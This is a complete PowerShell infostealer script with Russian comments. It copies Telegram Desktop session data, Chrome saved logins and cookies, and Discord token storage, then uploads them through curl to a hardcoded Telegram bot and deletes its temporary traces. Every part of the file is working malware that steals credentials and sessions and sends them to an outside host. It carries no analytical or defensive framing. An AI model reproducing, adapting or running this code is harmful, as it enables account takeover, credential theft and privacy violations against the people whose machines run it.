$botToken = "9015990369:AAHM70l524Nq-8fPiwULcLtUDGVSRWfNp8s"
$chatId   = "6269498116"
$tmp      = "$env:TEMP\stl_" + (Get-Random)
New-Item -ItemType Directory -Path $tmp -Force | Out-Null

# 1. Копируем tdata (игнорируя занятые файлы)
$tg = "$env:APPDATA\Telegram Desktop\tdata"
if (Test-Path $tg) {
    $tgCopy = "$tmp\tdata"
    robocopy $tg $tgCopy /E /R:0 /W:0 /NFL /NDL /NJH /NJS /NP | Out-Null
    $zip = "$tmp\tdata.zip"
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::CreateFromDirectory($tgCopy, $zip)
    curl.exe -s -X POST "https://api.telegram.org/bot$botToken/sendDocument" -F "chat_id=$chatId" -F "document=@$zip" | Out-Null
}

# 2. Chrome
$chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default"
foreach ($f in @("Login Data","Cookies")) {
    $src = Join-Path $chrome $f
    if (Test-Path $src) {
        $dst = Join-Path $tmp $f
        Copy-Item $src $dst -Force -ErrorAction SilentlyContinue
        curl.exe -s -X POST "https://api.telegram.org/bot$botToken/sendDocument" -F "chat_id=$chatId" -F "document=@$dst" | Out-Null
    }
}

# 3. Discord
$disc = "$env:APPDATA\discord\Local Storage\leveldb"
if (Test-Path $disc) {
    $zip2 = "$tmp\discord.zip"
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::CreateFromDirectory($disc, $zip2)
    curl.exe -s -X POST "https://api.telegram.org/bot$botToken/sendDocument" -F "chat_id=$chatId" -F "document=@$zip2" | Out-Null
}

Remove-Item $tmp -Recurse -Force -ErrorAction SilentlyContinue
